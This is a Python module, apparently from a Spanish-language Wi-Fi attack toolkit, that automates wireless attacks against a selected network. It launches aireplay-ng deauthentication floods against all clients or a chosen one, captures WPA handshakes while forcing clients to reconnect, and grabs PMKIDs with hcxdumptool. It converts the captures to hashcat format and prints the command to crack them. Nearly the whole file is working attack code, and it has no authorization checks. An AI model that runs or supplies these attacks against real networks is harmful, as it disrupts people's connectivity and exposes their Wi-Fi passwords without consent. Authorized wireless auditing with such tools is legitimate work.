#!/usr/bin/env python3
"""Ataques sobre la red objetivo: deauth, captura de handshake y PMKID."""

import os
import re
import time
import subprocess

from utilitis.activeDisable import loadMonitorIface
from utilitis.terminal import launchInTerminal
from utilitis.showClients import selectClient
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, RESET,
    capturesPath, requireTools, runCommand, setChannel, shQuote,
    isValidBssid, isValidChannel, isValidIface, isValidMac,
)
from utilitis.jobs import registerJob
from config.logEvent import logEvent


def _offerJobControl(proc, title, jobType, command, target):
    """Ofrece dejar un ataque corriendo en segundo plano o detenerlo ahora.

    El ataque se lanza en una ventana externa que sobrevive al menu. Esta
    funcion permite registrarlo como trabajo activo (para verlo y detenerlo
    luego) o pararlo inmediatamente.

    Args:
        proc: Objeto devuelto por launchInTerminal (con terminate/wait y pidFile).
        title: Titulo legible del ataque.
        jobType: Tipo corto del ataque, por ejemplo "deauth-client".
        command: Comando real en ejecucion.
        target: Descripcion del objetivo (essid/bssid).
    """
    print(f"\n{GRAY}El ataque corre en una ventana externa.{RESET}")
    print("1. Dejarlo en segundo plano (seguira corriendo)")
    print("2. Detenerlo ahora")
    choice = input("--> ").strip()

    if choice == "2":
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except Exception:
            pass
        print(f"{YELLOW}[*] Ataque detenido.{RESET}")
        return

    # Por defecto se deja corriendo y se registra para gestionarlo despues.
    registerJob(title, jobType, command, proc.pidFile, target)
    print(f"{GREEN}[+] Ataque en segundo plano. Gestionalo desde el menu de ataques activos.{RESET}")


def prepareTarget(target):
    """Valida objetivo/interfaz y fija el canal. Devuelve (iface, bssid, ch)."""
    if not target:
        print(f"{RED}[!] No hay red seleccionada.{RESET}")
        return None
    iface = loadMonitorIface()
    if not iface:
        print(f"{RED}[!] No hay interfaz en modo monitor.{RESET}")
        return None
    bssid = target["bssid"]
    ch = target["ch"]
    # Validamos antes de interpolar en el comando que se ejecuta como root.
    if not isValidIface(iface):
        print(f"{RED}[!] Nombre de interfaz no valido: {iface}{RESET}")
        return None
    if not isValidBssid(bssid):
        print(f"{RED}[!] BSSID no valido: {bssid}{RESET}")
        return None
    if not isValidChannel(ch):
        print(f"{RED}[!] Canal no valido: {ch}{RESET}")
        return None
    setChannel(iface, ch)
    return iface, bssid, ch


def _askCount(prompt="Numero de paquetes deauth (0 = continuo) [10]: "):
    raw = input(prompt).strip()
    if raw == "":
        return "10"
    return raw if raw.isdigit() else "10"


def deauthNetwork(target):
    """Deautenticacion masiva (broadcast) contra todos los clientes del AP."""
    if not requireTools("aireplay-ng"):
        return
    prep = prepareTarget(target)
    if not prep:
        return
    iface, bssid, ch = prep

    count = _askCount()
    print(f"\n{YELLOW}[*] Deauth broadcast contra {target['essid']} ({bssid}) en canal {ch}.{RESET}")
    if count == "0":
        print(f"{GRAY}    Modo continuo: cierra la ventana o pulsa Ctrl+C para detener.{RESET}")

    command = f"aireplay-ng --deauth {count} -a {bssid} {iface}"
    proc = launchInTerminal("Deauth broadcast", command, keepOpen=True)
    if not proc:
        return
    logEvent(f"Deauth broadcast contra {bssid} (count={count})")
    _offerJobControl(
        proc, "Deauth broadcast", "deauth-broadcast", command,
        f"{target['essid']} [{bssid}]",
    )
    input("\nENTER para volver al menu...")


def deauthClient(target):
    """Deautenticacion dirigida a un cliente concreto de la red."""
    if not requireTools("aireplay-ng"):
        return
    prep = prepareTarget(target)
    if not prep:
        return
    iface, bssid, ch = prep

    print(f"{GRAY}[*] Escaneando clientes de {target['essid']}...{RESET}")
    clientMac = selectClient(target)
    if not clientMac:
        return
    if not isValidMac(clientMac):
        print(f"{RED}[!] MAC de cliente no valida: {clientMac}{RESET}")
        return

    # selectClient reinicia el canal via airodump; lo volvemos a fijar.
    setChannel(iface, ch)
    count = _askCount()
    print(f"\n{YELLOW}[*] Deauth a {clientMac} en {target['essid']} ({bssid}).{RESET}")

    command = f"aireplay-ng --deauth {count} -a {bssid} -c {clientMac} {iface}"
    proc = launchInTerminal("Deauth cliente", command, keepOpen=True)
    if not proc:
        return
    logEvent(f"Deauth dirigido a {clientMac} en {bssid} (count={count})")
    _offerJobControl(
        proc, "Deauth cliente", "deauth-client", command,
        f"{clientMac} en {target['essid']} [{bssid}]",
    )
    input("\nENTER para volver al menu...")


_HANDSHAKE_RE = re.compile(r"\(?\s*([1-9]\d*)\s+handshake", re.IGNORECASE)


def _handshakePresent(capFile):
    """Comprueba con aircrack-ng si el .cap contiene al menos un handshake WPA.

    aircrack-ng lista las redes de la captura con una columna que indica cuantos
    handshakes se detectaron, con formatos como ``1 handshake`` o
    ``(2 handshakes)``. Buscamos cualquier recuento mayor que cero en lugar de
    una cadena fija para no pasar por alto las capturas con varios handshakes.
    """
    try:
        res = subprocess.run(
            ["aircrack-ng", capFile],
            capture_output=True, text=True, timeout=30,
        )
    except Exception:
        return False
    return bool(_HANDSHAKE_RE.search(res.stdout or ""))


def captureHandshake(target):
    """Captura el handshake WPA/WPA2 lanzando airodump-ng + deauth opcional."""
    if not requireTools("airodump-ng", "aireplay-ng", "aircrack-ng"):
        return
    prep = prepareTarget(target)
    if not prep:
        return
    iface, bssid, ch = prep

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    outBase = outDir / f"handshake_{safe}"

    for f in outDir.glob(f"handshake_{safe}*"):
        try:
            os.remove(f)
        except Exception:
            pass

    print(f"\n{YELLOW}[*] Capturando handshake de {target['essid']} ({bssid}) canal {ch}.{RESET}")
    print(f"{GRAY}    Observa la ventana de airodump: arriba a la derecha aparecera")
    print(f"    'WPA handshake: {bssid}' cuando se capture.{RESET}")

    dumpProc = launchInTerminal(
        "Captura handshake",
        f"airodump-ng --bssid {bssid} --channel {ch} --write {shQuote(str(outBase))} {iface}",
        keepOpen=True,
    )
    if not dumpProc:
        return

    time.sleep(2)
    sendDeauth = input("\n¿Enviar deauth para forzar la reconexion? (s/n): ").strip().lower()
    if sendDeauth in ("s", "y"):
        launchInTerminal(
            "Deauth (handshake)",
            f"aireplay-ng --deauth 5 -a {bssid} {iface}",
            keepOpen=False,
        )

    input("\nPulsa ENTER cuando veas 'WPA handshake' (o para abortar)...")
    dumpProc.terminate()
    try:
        dumpProc.wait(timeout=3)
    except Exception:
        pass
    time.sleep(1)

    capFile = f"{outBase}-01.cap"
    if not os.path.exists(capFile):
        print(f"{RED}[!] No se genero el archivo de captura.{RESET}")
        return

    # Validacion reforzada: combina cowpatty/tshark/aircrack-ng para decidir si
    # el handshake es realmente crackeable, no solo si airodump lo marco.
    from utilitis.validate import verifyHandshake
    from utilitis import session

    report = verifyHandshake(capFile, bssid)
    if report.valid:
        print(f"{GREEN}[+] Handshake capturado y verificado:{RESET} {capFile}")
        print(f"{GRAY}    {report.summary()}{RESET}")
        logEvent(f"Handshake capturado para {bssid}: {capFile} ({report.source})")
    else:
        print(f"{YELLOW}[!] No se detecto un handshake valido en {capFile}.{RESET}")
        print(f"{GRAY}    {report.summary()}{RESET}")
        print(f"{GRAY}    Intentalo de nuevo cuando haya clientes conectados.{RESET}")
    session.record(
        "handshake-capture",
        bssid=bssid,
        essid=target.get("essid"),
        valid=report.valid,
        source=report.source,
        file=capFile,
    )
    input("\nENTER para volver al menu...")


def capturePMKID(target):
    """Ataque PMKID (sin clientes) con hcxdumptool + conversion a hash 22000."""
    if not requireTools("hcxdumptool"):
        return
    prep = prepareTarget(target)
    if not prep:
        return
    iface, bssid, ch = prep

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    pcap = outDir / f"pmkid_{safe}.pcapng"
    if pcap.exists():
        try:
            pcap.unlink()
        except Exception:
            pass

    print(f"\n{YELLOW}[*] Ataque PMKID contra {target['essid']} ({bssid}).{RESET}")
    print(f"{GRAY}    Deja correr hcxdumptool unos segundos y cierra la ventana.{RESET}")

    proc = launchInTerminal(
        "Captura PMKID",
        f"hcxdumptool -i {iface} -w {shQuote(str(pcap))} --rds=1",
        keepOpen=True,
    )
    if not proc:
        return

    input("\nPulsa ENTER cuando termines la captura...")
    proc.terminate()
    try:
        proc.wait(timeout=3)
    except Exception:
        pass

    if not pcap.exists():
        print(f"{RED}[!] No se genero la captura PMKID.{RESET}")
        return

    logEvent(f"Captura PMKID para {bssid}: {pcap}")
    from utilitis import session
    session.record("pmkid-capture", bssid=bssid, essid=target.get("essid"), file=str(pcap))

    # Conversion opcional al formato hashcat 22000
    from shutil import which
    if which("hcxpcapngtool"):
        hashFile = outDir / f"pmkid_{safe}.22000"
        runCommand(
            ["hcxpcapngtool", "-o", str(hashFile), str(pcap)],
            timeout=120,
        )
        if hashFile.exists() and hashFile.stat().st_size > 0:
            print(f"{GREEN}[+] Hash PMKID/EAPOL exportado:{RESET} {hashFile}")
            print(f"{GRAY}    Crackealo con hashcat -m 22000 {hashFile} <diccionario>{RESET}")
        else:
            print(f"{YELLOW}[!] No se extrajo ningun PMKID/EAPOL valido.{RESET}")
    else:
        print(f"{GREEN}[+] Captura guardada:{RESET} {pcap}")
        print(f"{GRAY}    Instala hcxtools (hcxpcapngtool) para convertir a formato hashcat.{RESET}")

    input("\nENTER para volver al menu...")
